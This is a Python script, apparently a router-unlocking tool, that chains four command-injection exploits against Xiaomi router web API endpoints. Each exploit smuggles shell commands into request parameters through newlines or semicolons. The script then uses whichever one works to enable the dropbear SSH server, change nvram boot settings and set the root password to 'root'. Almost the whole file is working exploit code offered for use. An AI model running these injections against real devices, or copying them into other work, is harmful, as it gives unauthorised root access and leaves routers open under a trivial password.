#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import sys
import time
import requests

import xmir_base
from gateway import *

web_password = True
if len(sys.argv) > 1 and sys.argv[0].endswith('connect6.py'):
    if sys.argv[1]:
        web_password = sys.argv[1]

try:
    gw = inited_gw
except NameError:
    gw = create_gateway(die_if_sshOk = False, web_login = web_password)


def exploit_1(cmd, api = 'API/misystem/arn_switch'):
    # vuln/exploit author: ?????????
    cmd = cmd.replace(';', '\n')
    params = { 'open': 0, 'mode': 1, 'level': "\n" + cmd + "\n" }
    res = gw.api_request(api, params, resp = 'text')
    time.sleep(0.5)
    return res

def exploit_2(cmd, api = 'API/xqsystem/start_binding'):
    # vuln/exploit author: ?????????
    cmd = cmd.replace(';', '\n')
    params = { 'uid': 1234, 'key': "1234' -X \n" + cmd + "\n logger -t X 'X" }
    try:
        res = gw.api_request(api, params, resp = 'text', timeout = 1.5)
    except requests.exceptions.ReadTimeout:
        res = ''
    return res

def exploit_3(cmd, api = 'API/xqsystem/set_mac_filter'):
    # vuln/exploit author: ?????????
    if '\n' in cmd:
        raise ValueError('Incorrect shell command format')
    options = { 'add': 0, 'del': 1 }
    for action, option in options.items():
        time.sleep(0.05)
        time_ms = time.time_ns() // 1_000_000
        name = f'xxx ; uci set diag.config.usb_read_thr={time_ms} ; uci commit diag ; ' + cmd
        params = { 'mac': '00:00:00:00:00:33', 'name': name, 'option': option, 'wan': '' }
        try:
            res = gw.api_request(api, params, resp = 'text', timeout = 2)
        except requests.exceptions.ReadTimeout:
            res = ''
        if not res or '"code":0' not in res:
            return ''
        diag = gw.get_diag_paras(timeout = 2)
        if str(diag['usb_read_thr']) == str(time_ms):
            return res  # Ok
    return ''

def exploit_4(cmd, api = 'API/xqdatacenter/request'):
    ######
    # vuln/exploit author: SaulGoodMan1 ?????
    # reg_code: CVE-????????
    # publication: https://xz.aliyun.com/news/91619
    ######
    if '\n' in cmd:
        raise ValueError('Incorrect shell command format')
    params = { 'payload': '{"api":7,"dev":"a","vendor":";' + cmd + ';#","type":"a"}' }
    try:
        res = gw.api_request(api, params, resp = 'text', timeout = 1.5)
    except requests.exceptions.ReadTimeout:
        res = ''
    return res


# set default value for iperf_test_thr
gw.set_diag_iperf_test_thr(20)

vuln_test_num = 82000011
exec_cmd = None
exp_list = [ exploit_2, exploit_1, exploit_3, exploit_4 ]
exp_results = []
for idx, exp_func in enumerate(exp_list):
    exp_test_num = vuln_test_num + idx
    http_code, executed = 0, False
    try:
        res = exp_func(f"uci set diag.config.iperf_test_thr={exp_test_num} ; uci commit diag")
        http_code = gw.last_resp_code
        executed = (gw.get_diag_iperf_test_thr() == str(exp_test_num))
    except Exception:
        res = 'EXCEPTION'
    exp_results.append((exp_func.__name__, executed, http_code, (res or '').strip()))
    if executed:
        exec_cmd = exp_func
        break
    time.sleep(0.5)

# set default value for iperf_test_thr
gw.set_diag_iperf_test_thr(20)

if not exec_cmd:
    # Distinguish "API removed" from "API exists but rejects the parameters":
    # a 404/HTTP error means the handler is gone, 'ParameterError'/'code' in the
    # JSON body means the endpoint is still there but the firmware validates its
    # input now. This is the difference between an old firmware and a patched one.
    print('')
    print('Exploit test results (executed = shell command actually ran):')
    for name, executed, http_code, resp in exp_results:
        print('  {:<14} http={:<4} executed={:<5} response={}'.format(
              name, http_code or '-', str(executed), resp[:120] or '<empty>'))
    print('')
    raise ExploitNotWorked(
        'Exploits "arn_switch/start_binding/set_mac_filter/datacenter7" not working!!! '
        'See the table above: http=404 means the API was removed in this firmware, '
        '"ParameterError" means the API still exists but the parameters are validated now.')

if exec_cmd == exploit_1:
    print('Exploit "arn_switch" detected!') 

if exec_cmd == exploit_2:
    print('Exploit "start_binding" detected!') 

if exec_cmd == exploit_3:
    print('Exploit "set_mac_filter" detected!') 

if exec_cmd == exploit_4:
    print('Exploit "datacenter7" detected!') 


exec_cmd(r"sed -i 's/release/XXXXXX/g' /etc/init.d/dropbear")
exec_cmd(r"nvram set ssh_en=1 ; nvram set boot_wait=on ; nvram set bootdelay=3 ; nvram commit")
exec_cmd(r"echo -e 'root\nroot' > /tmp/psw.txt ; passwd root < /tmp/psw.txt")
exec_cmd(r"/etc/init.d/dropbear enable")

print('Run SSH server on port 22 ...')
exec_cmd(r"/etc/init.d/dropbear restart")
exec_cmd(r"logger -t XMiR ___completed___")

time.sleep(0.5)

gw.post_connect(exec_cmd)
